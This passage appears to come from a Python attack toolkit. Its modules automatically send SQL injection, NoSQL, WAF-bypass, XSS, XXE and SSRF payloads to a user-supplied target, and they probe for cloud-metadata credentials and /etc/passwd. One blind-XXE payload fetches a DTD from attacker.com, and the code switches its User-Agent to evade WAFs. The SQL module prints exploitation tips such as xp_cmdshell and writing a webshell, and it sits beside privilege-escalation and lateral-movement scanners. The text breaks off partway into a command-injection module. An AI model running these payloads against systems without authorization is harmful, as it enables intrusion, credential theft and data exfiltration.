            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
            "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
            "' AND updatexml(1,concat(0x7e,(SELECT version()),0x7e),1)--",
            "1' AND GTID_ON_ERROR(CONCAT('~',version(),'~'))--",
        ],
        'Blind Boolean': [
            "' AND '1'='1",
            "' AND '1'='2",
            "' AND SUBSTRING(@@version,1,1)='5",
            "' AND SUBSTRING(@@version,1,1)='4",
            "' AND (SELECT COUNT(*) FROM users)>0--",
            "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
            "1' AND 1=1--",
            "1' AND 1=2--",
        ],
        'Blind Time': [
            "'; WAITFOR DELAY '0:0:5'--",
            "' AND SLEEP(5)--",
            "' AND SLEEP(5)#",
            "' AND BENCHMARK(10000000,SHA1('test'))--",
            "'; SELECT pg_sleep(5)--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "1' AND IF(1=1,SLEEP(5),0)--",
        ],
        'NoSQL Injection': [
            '{"$gt":""}',
            '{"$ne":null}',
            '{"$regex":".*"}',
            '{"$gt":{"$ne":null}}',
            "true, $where: '1 == 1'",
            "'; return this--",
            '{"$or":[{"username":"admin"},{"username":{"$ne":""}}]}',
        ],
        'WAF Bypass': [
            "' /**/UNION/**/SELECT/**/1,2,3--",
            "'%20UNION%20SELECT%201,2,3--",
            "' UNION\tSELECT\t1,2,3--",
            "' UNION\nSELECT\n1,2,3--",
            "%27%20UNION%20SELECT%201,2,3--",
            "' /*!UNION*/ /*!SELECT*/ 1,2,3--",
            "' uNiOn SeLeCt 1,2,3--",
            "1' AnD 1=1--",
            "' aNd '1'='1",
        ],
    }

    # SQL error patterns (expanded)
    sql_errors = {
        'MySQL': ['mysql_fetch','you have an error in your sql syntax','warning: mysql',
                  'unclosed quotation mark','mysql.server','myisammrg'],
        'PostgreSQL': ['postgresql','pg_query','pg_query_params','syntax error at or near',
                       'unterminated','pg_fetch','pgresult'],
        'MSSQL': ['microsoft ole db','odbc sql server','sql server','mssql','microsoft sql',
                  'conversion failed','unclosed quotation mark','incorrect syntax'],
        'Oracle': ['ora-01756','ora-00933','ora-01722','ora-00904','ora-00936','oracle error',
                   'quoted string not properly terminated'],
        'SQLite': ['sqlite3','sqlite_error','sqlite','near "": syntax error',
                   'unrecognized token','incomplete input'],
        'Generic': ['sql syntax','syntax error','sql error','database error','db error',
                    'unclosed quotation','quoted string','unterminated string'],
    }

    vulns = []
    db_type = None
    t0 = time.time()

    # Phase 1: WAF Detection
    out(f"  PHASE 1: WAF/IDS Detection", C.CY + C.BOLD)
    waf_detected = False
    try:
        # Test with obvious malicious payload
        test_url = url.split('=')[0] + "=' OR 1=1--"
        r_test = requests.get(test_url, timeout=8, headers={'User-Agent':'Mozilla/5.0'})
        if r_test.status_code == 403:
            waf_detected = True
            out(f"  [!] WAF DETECTED — HTTP 403 on test payload", C.R + C.BOLD, indent=4)
        elif r_test.status_code == 406:
            waf_detected = True
            out(f"  [!] WAF DETECTED — HTTP 406 (Not Acceptable)", C.R + C.BOLD, indent=4)
        elif 'blocked' in r_test.text.lower() or 'forbidden' in r_test.text.lower():
            waf_detected = True
            out(f"  [!] WAF DETECTED — Block page response", C.R + C.BOLD, indent=4)
        else:
            out(f"  [✓] No WAF detected (HTTP {r_test.status_code})", C.G, indent=4)
    except Exception as e:
        out(f"  [i] WAF check inconclusive: {e}", C.DIM, indent=4)

    # Phase 2: DB Fingerprinting
    out(f"\n  PHASE 2: Database Fingerprinting", C.CY + C.BOLD)
    # Try to identify DB by error messages
    fingerprint_payloads = [
        ("'", "generic quote"),
        ("1'", "integer with quote"),
        ("1 AND 1=1", "boolean true"),
        ("1 AND 1=2", "boolean false"),
    ]
    for payload, desc in fingerprint_payloads:
        try:
            test_u = url.split('=')[0] + "=" + requests.utils.quote(payload)
            r_fp = requests.get(test_u, timeout=6, headers={'User-Agent':'Mozilla/5.0'})
            body_lower = r_fp.text.lower()
            for db_name, patterns in sql_errors.items():
                for pat in patterns:
                    if pat in body_lower:
                        db_type = db_name
                        out(f"  [!] Database identified: {C.R}{db_name}{C.RESET} (pattern: '{pat}')", C.Y, indent=4)
                        break
                if db_type: break
            if db_type: break
        except:
            pass
    if not db_type:
        out(f"  [i] Database type: Unknown (will test all patterns)", C.DIM, indent=4)

    # Phase 3: Vulnerability Testing
    out(f"\n  PHASE 3: Vulnerability Testing", C.CY + C.BOLD)
    total_payloads = sum(len(v) for v in payloads.values())
    tested = 0

    for attack_type, payload_list in payloads.items():
        out(f"\n  [{attack_type}] ({len(payload_list)} payloads):", C.CY + C.BOLD)

        for payload in payload_list:
            tested += 1
            try:
                # URL construction
                if '&' in url:
                    base, rest = url.split('&', 1)
                    param_name, param_val = base.split('=')
                    test_url = f"{param_name}={requests.utils.quote(payload)}&{rest}"
                else:
                    param_name, param_val = url.split('=')
                    test_url = f"{param_name}={requests.utils.quote(payload)}"

                # Use different UA if WAF detected
                ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' if waf_detected else 'sqlmap/1.0'
                r = requests.get(test_url, timeout=8, headers={'User-Agent': ua})
                body = r.text.lower()

                # Check for SQL errors
                for db_name, patterns in sql_errors.items():
                    for err in patterns:
                        if err in body:
                            vulns.append((attack_type, payload, f"{db_name} error: {err}", r.status_code))
                            out(f"  [!!!] VULNERABLE: {attack_type} ({db_name})", C.R + C.BOLD, indent=4)
                            out(f"    Payload : {payload[:55]}", C.R, indent=4)
                            out(f"    Error   : {err}", C.R, indent=4)
                            out(f"    HTTP    : {r.status_code} ({len(r.text)} bytes)", C.DIM, indent=4)
                            Report.add("SQLi Auto", attack_type, f"{payload[:40]} → {db_name}: {err}", "critical")
                            break
                    else:
                        continue
                    break

                # Check for time-based
                if 'time' in attack_type.lower() and r.elapsed.total_seconds() > 4:
                    vulns.append((attack_type, payload, f"Time delay: {r.elapsed.total_seconds():.1f}s", r.status_code))
                    out(f"  [!!!] TIME-BASED SQLi CONFIRMED", C.R + C.BOLD, indent=4)
                    out(f"    Payload : {payload[:55]}", C.R, indent=4)
                    out(f"    Delay   : {r.elapsed.total_seconds():.1f}s", C.R, indent=4)
                    Report.add("SQLi Auto", "time_based", f"{payload[:40]} → {r.elapsed.total_seconds():.1f}s delay", "critical")

                # Boolean-based detection (compare response lengths)
                if 'boolean' in attack_type.lower():
                    if "'1'='1" in payload and len(r.text) > 100:
                        true_len = len(r.text)
                        # Test false condition
                        false_payload = payload.replace("'1'='1", "'1'='2")
                        false_url = url.split('=')[0] + "=" + requests.utils.quote(false_payload)
                        r_false = requests.get(false_url, timeout=6)
                        false_len = len(r_false.text)
                        if true_len > 0 and false_len > 0 and abs(true_len - false_len) > 500:
                            vulns.append((attack_type, payload, f"Boolean blind: {true_len} vs {false_len} bytes", r.status_code))
                            out(f"  [!!!] BOOLEAN-BASED SQLi CONFIRMED", C.R + C.BOLD, indent=4)
                            out(f"    True len : {true_len} bytes", C.R, indent=4)
                            out(f"    False len: {false_len} bytes", C.R, indent=4)
                            Report.add("SQLi Auto", "boolean_blind", f"Response diff: {true_len} vs {false_len}", "critical")

            except:
                pass

    elapsed = time.time() - t0

    # Phase 4: Exploitation Summary
    out(f"\n  {'═'*58}", C.CY)
    out(f"  SQLi RESULTS ({elapsed:.1f}s)", C.CY + C.BOLD)
    out(f"  {'═'*58}", C.CY)
    out(f"  Payloads tested  : {tested}", C.W, indent=4)
    out(f"  Vulnerabilities  : {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)
    if db_type:
        out(f"  Database type    : {db_type}", C.Y, indent=4)
    out(f"  WAF detected     : {'YES' if waf_detected else 'No'}", C.R if waf_detected else C.G, indent=4)

    if vulns:
        out(f"\n  ALL SQLi VULNERABILITIES:", C.R + C.BOLD)
        for i, (vtype, payload, evidence, status) in enumerate(vulns, 1):
            out(f"  [{i}] [{vtype}] {payload[:50]}", C.R, indent=4)
            out(f"      Evidence: {evidence}", C.Y, indent=4)

        # DB-specific exploitation hints
        out(f"\n  EXPLOITATION GUIDE:", C.Y + C.BOLD)
        if db_type == 'MySQL':
            out(f"  → UNION SELECT: Extract data with UNION-based injection", C.W, indent=4)
            out(f"  → load_file(): Read server files", C.W, indent=4)
            out(f"  → INTO OUTFILE: Write webshell (if FILE privilege)", C.W, indent=4)
        elif db_type == 'PostgreSQL':
            out(f"  → pg_read_file(): Read server files", C.W, indent=4)
            out(f"  → COPY TO: Export data to file", C.W, indent=4)
            out(f"  → dblink: Pivot to other databases", C.W, indent=4)
        elif db_type == 'MSSQL':
            out(f"  → xp_cmdshell: OS command execution", C.W, indent=4)
            out(f"  → OPENROWSET: Read files / pivot", C.W, indent=4)
            out(f"  → BULK INSERT: Import data", C.W, indent=4)
        elif db_type == 'Oracle':
            out(f"  → DBMS_PIPE: Out-of-band data extraction", C.W, indent=4)
            out(f"  → UTL_HTTP: HTTP-based data exfiltration", C.W, indent=4)
            out(f"  → ALL_TAB_COLUMNS: Enumerate schema", C.W, indent=4)
        elif db_type == 'SQLite':
            out(f"  → sqlite_version(): Version info", C.W, indent=4)
            out(f"  → group_concat(): String aggregation", C.W, indent=4)
            out(f"  → load_extension(): If enabled", C.W, indent=4)

        out(f"\n  REMEDIATION:", C.Y + C.BOLD)
        out(f"  1. Use parameterized queries (prepared statements)", C.W, indent=4)
        out(f"  2. Input validation and sanitization (allowlist)", C.W, indent=4)
        out(f"  3. WAF rules for SQL injection patterns", C.W, indent=4)
        out(f"  4. Least privilege database accounts", C.W, indent=4)
        out(f"  5. Disable verbose error messages in production", C.W, indent=4)
    else:
        out(f"\n  [✓] No SQL injection vulnerabilities detected", C.G + C.BOLD)
        out(f"  Note: Manual testing recommended for complex scenarios", C.DIM, indent=4)

    Report.score("SQLi Auto", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 47: XSS AUTOMATION (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_xss_auto():
    """Automated XSS detection — reflected, stored, and DOM-based"""
    header("MODULE 47 — XSS AUTOMATION")
    url = input("  Target URL with parameter (e.g. http://target.com/search?q=test): ").strip()
    if not url.startswith('http'): url = 'https://' + url
    if '=' not in url:
        out("  [!] URL must contain a parameter (e.g. ?q=test)", C.R)
        return

    out(f"Testing XSS on {url}...\n", C.Y)

    # XSS payloads by type
    xss_payloads = {
        'Basic': [
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '<body onload=alert(1)>',
            '"><script>alert(1)</script>',
            "'><script>alert(1)</script>",
        ],
        'Event Handlers': [
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '<input onfocus=alert(1) autofocus>',
            '<details open ontoggle=alert(1)>',
            '<marquee onstart=alert(1)>',
        ],
        'JavaScript URI': [
            'javascript:alert(1)',
            'JaVaScRiPt:alert(1)',
            'javascript:alert(document.domain)',
            '&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)',
        ],
        'Polyglot': [
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
        ],
        'DOM-Based': [
            '#<script>alert(1)</script>',
            '#alert(1)',
            'document.location.hash',
        ],
    }

    vulns = []
    t0 = time.time()

    for attack_type, payload_list in xss_payloads.items():
        out(f"  Testing {attack_type} ({len(payload_list)} payloads)...", C.CY + C.BOLD)

        for payload in payload_list:
            try:
                # Inject payload
                if '&' in url:
                    base, rest = url.split('&', 1)
                    param_name, param_val = base.split('=')
                    test_url = f"{param_name}={requests.utils.quote(payload)}&{rest}"
                else:
                    param_name, param_val = url.split('=')
                    test_url = f"{param_name}={requests.utils.quote(payload)}"

                r = requests.get(test_url, timeout=6,
                                 headers={'User-Agent':'XSS-Tester/1.0'})

                # Check if payload is reflected
                if payload in r.text or payload.lower() in r.text.lower():
                    # Check if it's in a script context
                    in_script = '<script>' in r.text.lower() or 'on' in payload.lower()
                    severity = 'CRITICAL' if in_script else 'HIGH'
                    vulns.append((attack_type, payload, severity))
                    out(f"  [!!!] XSS FOUND: {attack_type}", C.R + C.BOLD, indent=4)
                    out(f"    Payload : {payload[:60]}", C.R, indent=4)
                    out(f"    Severity: {severity}", C.R, indent=4)
                    Report.add("XSS Auto", attack_type, f"{payload[:40]} reflected", severity.lower())

                # Check for encoded reflection
                elif requests.utils.quote(payload) in r.text:
                    vulns.append((attack_type, payload, 'MEDIUM'))
                    out(f"  [!] Encoded reflection: {payload[:40]}", C.Y, indent=4)

            except:
                pass

    elapsed = time.time() - t0

    out(f"\n  XSS AUTOMATION RESULTS ({elapsed:.1f}s):", C.CY + C.BOLD)
    out(f"  Payloads tested : {sum(len(v) for v in xss_payloads.values())}", C.W, indent=4)
    out(f"  Vulnerabilities : {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL XSS VULNERABILITIES:", C.R + C.BOLD)
        for vtype, payload, sev in vulns:
            out(f"    [{sev}] {vtype}: {payload[:50]}", C.R, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Output encoding (HTML entities)", C.W, indent=4)
        out(f"  2. Content Security Policy (CSP)", C.W, indent=4)
        out(f"  3. Input validation (whitelist)", C.W, indent=4)
        out(f"  4. HttpOnly + Secure cookies", C.W, indent=4)

    Report.score("XSS Auto", max(0, 100 - len(vulns) * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 48: XXE / SSRF CHAIN (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_xxe_ssrf_chain():
    """XXE (XML External Entity) and SSRF chaining attacks"""
    header("MODULE 48 — XXE / SSRF CHAIN")
    url = input("  Target URL (accepts XML/JSON): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing XXE and SSRF on {url}...\n", C.Y)

    vulns = []

    # XXE payloads
    xxe_payloads = {
        'File Read': f'''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>''',
        'SSRF via XXE': f'''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root><data>&xxe;</data></root>''',
        'Blind XXE (OOB)': f'''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>
<root><data>test</data></root>''',
        'Parameter Entity': f'''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % pe SYSTEM "file:///etc/passwd"><!ENTITY % dtd SYSTEM "http://attacker.com/dtd">%dtd;]>
<root>&send;</root>''',
    }

    # SSRF targets
    ssrf_targets = [
        ('AWS Metadata', 'http://169.254.169.254/latest/meta-data/'),
        ('AWS IAM Role', 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'),
        ('GCP Metadata', 'http://metadata.google.internal/computeMetadata/v1/'),
        ('Azure IMDS', 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'),
        ('Localhost', 'http://127.0.0.1/'),
        ('Internal DNS', 'http://10.0.0.1/'),
        ('Redis', 'dict://127.0.0.1:6379/info'),
        ('File Read', 'file:///etc/passwd'),
        ('File Read (Win)', 'file:///c:/windows/win.ini'),
    ]

    # Test XXE
    out(f"  Phase 1: XXE Testing ({len(xxe_payloads)} payloads)...", C.CY + C.BOLD)
    for name, payload in xxe_payloads.items():
        try:
            r = requests.post(url, data=payload, timeout=6,
                              headers={'Content-Type':'application/xml'})
            body = r.text.lower()

            # Check for file read success
            if 'root:' in body or 'for 16-bit' in body:
                vulns.append(('XXE File Read', name, 'CRITICAL'))
                out(f"  [!!!] XXE File Read SUCCESS: {name}", C.R + C.BOLD, indent=4)
                out(f"    Evidence: {r.text[:100]}", C.R, indent=4)
                Report.add("XXE/SSRF", "xxe_file_read", name, "critical")

            # Check for SSRF via XXE
            elif 'ami-id' in body or 'instance-id' in body or 'security-credentials' in body:
                vulns.append(('XXE SSRF', name, 'CRITICAL'))
                out(f"  [!!!] XXE SSRF SUCCESS: {name}", C.R + C.BOLD, indent=4)
                out(f"    Cloud metadata exposed!", C.R, indent=4)
                Report.add("XXE/SSRF", "xxe_ssrf", name, "critical")

        except:
            pass

    # Test SSRF via JSON
    out(f"\n  Phase 2: SSRF via JSON ({len(ssrf_targets)} targets)...", C.CY + C.BOLD)
    for target_name, ssrf_url in ssrf_targets:
        try:
            json_payload = {'url': ssrf_url, 'target': ssrf_url, 'path': ssrf_url}
            r = requests.post(url, json=json_payload, timeout=6,
                              headers={'Content-Type':'application/json'})
            body = r.text.lower()

            # Check for SSRF success indicators
            if 'ami-id' in body or 'root:x:0:0' in body or 'for 16-bit' in body:
                vulns.append(('SSRF JSON', target_name, 'CRITICAL'))
                out(f"  [!!!] SSRF via JSON: {target_name}", C.R + C.BOLD, indent=4)
                out(f"    URL: {ssrf_url}", C.R, indent=4)
                Report.add("XXE/SSRF", f"ssrf_{target_name}", ssrf_url, "critical")

        except:
            pass

    out(f"\n  XXE/SSRF CHAIN RESULTS:", C.CY + C.BOLD)
    out(f"  Vulnerabilities: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL VULNERABILITIES:", C.R + C.BOLD)
        for vtype, name, sev in vulns:
            out(f"    [{sev}] {vtype}: {name}", C.R, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Disable external entities in XML parser", C.W, indent=4)
        out(f"  2. Validate and sanitize all URLs", C.W, indent=4)
        out(f"  3. Use allowlist for permitted domains", C.W, indent=4)
        out(f"  4. Network segmentation for internal services", C.W, indent=4)

    Report.score("XXE/SSRF Chain", max(0, 100 - len(vulns) * 30))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 49: PRIVILEGE ESCALATION CHECKER (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_privesc_check():
    """Check for privilege escalation vectors on Windows/Linux"""
    header("MODULE 49 — PRIVILEGE ESCALATION CHECKER")
    out("[1] Windows Privilege Escalation", C.W)
    out("[2] Linux Privilege Escalation", C.W)

    choice = input("\n  Choice: ").strip()
    vulns = []

    if choice == '1':
        out(f"\n  Checking Windows privilege escalation vectors...\n", C.Y)

        # Check 1: User privileges
        out(f"  [1] Current User Privileges:", C.CY + C.BOLD)
        try:
            result = subprocess.run(['whoami', '/priv'], capture_output=True, text=True, timeout=5)
            privs = result.stdout
            dangerous_privs = ['SeDebugPrivilege', 'SeImpersonatePrivilege', 'SeAssignPrimaryTokenPrivilege',
                               'SeTcbPrivilege', 'SeBackupPrivilege', 'SeRestorePrivilege',
                               'SeLoadDriverPrivilege', 'SeTakeOwnershipPrivilege']
            for priv in dangerous_privs:
                if priv in privs and 'Enabled' in privs.split(priv)[1][:20]:
                    vulns.append(('Dangerous Privilege', priv, 'HIGH'))
                    out(f"  [!] {priv}: ENABLED", C.R, indent=4)
                    Report.add("Privesc", priv, "Enabled", "high")
        except:
            pass

        # Check 2: Unquoted service paths
        out(f"\n  [2] Unquoted Service Paths:", C.CY + C.BOLD)
        try:
            result = subprocess.run(['wmic', 'service', 'get', 'name,pathname', '/format:csv'],
                                    capture_output=True, text=True, timeout=10)
            for line in result.stdout.split('\n'):
                if ',' in line and '"' not in line and ' ' in line.split(',')[-1]:
                    path = line.split(',')[-1].strip()
                    if path and not path.startswith('\\SystemRoot') and ' ' in path:
                        vulns.append(('Unquoted Service Path', path, 'HIGH'))
                        out(f"  [!] {path}", C.R, indent=4)
                        Report.add("Privesc", "unquoted_path", path, "high")
        except:
            pass

        # Check 3: Weak service permissions
        out(f"\n  [3] Weak Service Permissions:", C.CY + C.BOLD)
        try:
            result = subprocess.run(['sc', 'query', 'type=', 'service', 'state=', 'all'],
                                    capture_output=True, text=True, timeout=10)
            services = [l.split(':')[-1].strip() for l in result.stdout.split('\n') if 'SERVICE_NAME' in l]
            for svc in services[:10]:  # Check first 10
                try:
                    sd = subprocess.run(['sc', 'sdshow', svc], capture_output=True, text=True, timeout=3)
                    if 'WD' in sd.stdout and '(A;;' in sd.stdout:
                        vulns.append(('Weak Service ACL', svc, 'HIGH'))
                        out(f"  [!] {svc}: World-writable", C.R, indent=4)
                        Report.add("Privesc", f"weak_svc_{svc}", "World-writable", "high")
                except:
                    pass
        except:
            pass

        # Check 4: AlwaysInstallElevated
        out(f"\n  [4] AlwaysInstallElevated (MSI):", C.CY + C.BOLD)
        try:
            result = subprocess.run(['reg', 'query', 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer',
                                     '/v', 'AlwaysInstallElevated'], capture_output=True, text=True, timeout=3)
            if '0x1' in result.stdout:
                vulns.append(('AlwaysInstallElevated', 'Enabled', 'CRITICAL'))
                out(f"  [!!!] AlwaysInstallElevated ENABLED — any user can install as SYSTEM!", C.R + C.BOLD, indent=4)
                Report.add("Privesc", "always_install", "Enabled", "critical")
        except:
            pass

        # Check 5: Stored credentials
        out(f"\n  [5] Stored Credentials:", C.CY + C.BOLD)
        try:
            result = subprocess.run(['cmdkey', '/list'], capture_output=True, text=True, timeout=5)
            if 'Target:' in result.stdout:
                creds = result.stdout.count('Target:')
                out(f"  [!] {creds} stored credentials found", C.R, indent=4)
                vulns.append(('Stored Credentials', f"{creds} found", 'MEDIUM'))
                Report.add("Privesc", "stored_creds", f"{creds} credentials", "medium")
        except:
            pass

    elif choice == '2':
        out(f"\n  Checking Linux privilege escalation vectors...\n", C.Y)

        # Check 1: SUID binaries
        out(f"  [1] SUID Binaries:", C.CY + C.BOLD)
        try:
            result = subprocess.run(['find', '/', '-perm', '-4000', '-type', 'f'],
                                    capture_output=True, text=True, timeout=10)
            suid_bins = [b for b in result.stdout.split('\n') if b]
            dangerous_suid = ['/bin/bash', '/bin/sh', '/usr/bin/python', '/usr/bin/perl',
                              '/usr/bin/vim', '/usr/bin/nano', '/usr/bin/less', '/usr/bin/more']
            for b in suid_bins:
                if any(d in b for d in dangerous_suid):
                    vulns.append(('SUID Binary', b, 'CRITICAL'))
                    out(f"  [!!!] {b}", C.R + C.BOLD, indent=4)
                    Report.add("Privesc", "suid", b, "critical")
            out(f"  Total SUID: {len(suid_bins)}", C.W, indent=4)
        except:
            pass

        # Check 2: Sudo permissions
        out(f"\n  [2] Sudo Permissions:", C.CY + C.BOLD)
        try:
            result = subprocess.run(['sudo', '-l'], capture_output=True, text=True, timeout=5)
            if 'NOPASSWD' in result.stdout:
                vulns.append(('Passwordless Sudo', 'ALL or critical commands', 'CRITICAL'))
                out(f"  [!!!] Passwordless sudo found!", C.R + C.BOLD, indent=4)
                Report.add("Privesc", "sudo_nopasswd", "Passwordless sudo", "critical")
        except:
            pass

        # Check 3: Writable /etc/passwd
        out(f"\n  [3] Writable Sensitive Files:", C.CY + C.BOLD)
        sensitive_files = ['/etc/passwd', '/etc/shadow', '/etc/sudoers']
        for f in sensitive_files:
            if os.path.exists(f) and os.access(f, os.W_OK):
                vulns.append(('Writable File', f, 'CRITICAL'))
                out(f"  [!!!] {f} is WRITABLE!", C.R + C.BOLD, indent=4)
                Report.add("Privesc", f"writable_{f}", "Writable", "critical")

    out(f"\n  PRIVESC CHECK RESULTS:", C.CY + C.BOLD)
    out(f"  Vectors found: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL PRIVESC VECTORS:", C.R + C.BOLD)
        for vtype, detail, sev in vulns:
            out(f"    [{sev}] {vtype}: {detail}", C.R, indent=4)

    Report.score("Privesc", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 50: LATERAL MOVEMENT DETECTION (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_lateral_movement():
    """Detect lateral movement techniques and tools on the network"""
    header("MODULE 50 — LATERAL MOVEMENT DETECTION")
    out("[1] Scan for Common Lateral Movement Ports", C.W)
    out("[2] Detect Pass-the-Hash/Pass-the-Ticket Tools", C.W)
    out("[3] Check for PsExec/WMI/WinRM Usage", C.W)

    choice = input("\n  Choice: ").strip()
    target = input("  Target IP/Subnet (e.g. 192.168.1.0/24 or 192.168.1.100): ").strip()
    if not target:
        return

    out(f"\n  Scanning for lateral movement indicators on {target}...\n", C.Y)

    vulns = []

    # Lateral movement ports
    lm_ports = {
        135: ('MSRPC', 'DCOM/PsExec'),
        139: ('NetBIOS', 'SMB lateral movement'),
        445: ('SMB', 'PsExec/WMI/SMBExec'),
        3389: ('RDP', 'Remote Desktop'),
        5985: ('WinRM HTTP', 'PowerShell Remoting'),
        5986: ('WinRM HTTPS', 'PowerShell Remoting'),
        22: ('SSH', 'Linux lateral movement'),
        5900: ('VNC', 'Remote control'),
        3306: ('MySQL', 'Database pivot'),
        1433: ('MSSQL', 'Database pivot'),
    }

    if choice == '1':
        # Scan ports
        out(f"  Scanning {len(lm_ports)} lateral movement ports...", C.CY + C.BOLD)

        # Determine if target is subnet or single IP
        if '/' in target:
            try:
                network = ipaddress.ip_network(target, strict=False)
                ips = [str(ip) for ip in network.hosts()][:254]
            except:
                ips = [target]
        else:
            ips = [target]

        def _scan_lm_port(ip, port):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                if s.connect_ex((ip, port)) == 0:
                    s.close()
                    return (ip, port, True)
                s.close()
            except:
                pass
            return (ip, port, False)

        with ThreadPoolExecutor(max_workers=100) as pool:
            futs = [pool.submit(_scan_lm_port, ip, port) for ip in ips for port in lm_ports.keys()]
            for f in as_completed(futs):
                ip, port, is_open = f.result()
                if is_open:
                    svc, technique = lm_ports[port]
                    color = C.R if port in (445, 3389, 5985) else C.Y
                    out(f"  [+] {ip}:{port} ({svc}) — {technique}", color, indent=4)
                    vulns.append((ip, port, svc, technique))
                    Report.add("Lateral Movement", f"{ip}:{port}", f"{svc} — {technique}", "high")

    elif choice == '2':
        # Detect PtH/PtT tools
        out(f"  Checking for Pass-the-Hash/Ticket tools...", C.CY + C.BOLD)
        suspicious_processes = ['mimikatz', 'psexec', 'wmiexec', 'smbexec', 'atexec',
                                'crackmapexec', 'impacket', 'secretsdump', 'pypykatz']
        try:
            result = subprocess.run(['tasklist', '/FO', 'CSV', '/NH'],
                                    capture_output=True, text=True, timeout=5)
            for proc in suspicious_processes:
                if proc.lower() in result.stdout.lower():
                    vulns.append(('Lateral Movement Tool', proc, 'CRITICAL'))
                    out(f"  [!!!] Tool detected: {proc}", C.R + C.BOLD, indent=4)
                    Report.add("Lateral Movement", "tool_detected", proc, "critical")
        except:
            pass

    elif choice == '3':
        # Check for PsExec/WMI/WinRM
        out(f"  Checking PsExec/WMI/WinRM usage...", C.CY + C.BOLD)

        # PsExec
        try:
            result = subprocess.run(['tasklist', '/FI', 'IMAGENAME eq PsExec.exe'],
                                    capture_output=True, text=True, timeout=3)
            if 'PsExec.exe' in result.stdout:
                vulns.append(('PsExec', 'Running', 'HIGH'))
                out(f"  [!] PsExec is running!", C.R, indent=4)
                Report.add("Lateral Movement", "psexec", "Running", "high")
        except:
            pass

        # WinRM
        try:
            result = subprocess.run(['sc', 'query', 'winrm'], capture_output=True, text=True, timeout=3)
            if 'RUNNING' in result.stdout:
                vulns.append(('WinRM', 'Enabled', 'MEDIUM'))
                out(f"  [!] WinRM service is running", C.Y, indent=4)
        except:
            pass

        # WMI
        try:
            result = subprocess.run(['sc', 'query', 'winmgmt'], capture_output=True, text=True, timeout=3)
            if 'RUNNING' in result.stdout:
                out(f"  [i] WMI service is running (normal)", C.W, indent=4)
        except:
            pass

    out(f"\n  LATERAL MOVEMENT RESULTS:", C.CY + C.BOLD)
    out(f"  Indicators found: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL INDICATORS:", C.R + C.BOLD)
        for v in vulns:
            if len(v) == 4:
                ip, port, svc, tech = v
                out(f"    {ip}:{port} ({svc}) — {tech}", C.R, indent=4)
            else:
                vtype, detail, sev = v
                out(f"    [{sev}] {vtype}: {detail}", C.R, indent=4)

    Report.score("Lateral Movement", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 51: COMMAND INJECTION AUTOMATION (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_cmd_injection():
    """Automated OS command injection detection and exploitation"""
    header("MODULE 51 — COMMAND INJECTION AUTOMATION")
    url = input("  Target URL with parameter (e.g. http://target.com/ping?ip=127.0.0.1): ").strip()
    if not url.startswith('http'): url = 'https://' + url
    if '=' not in url:
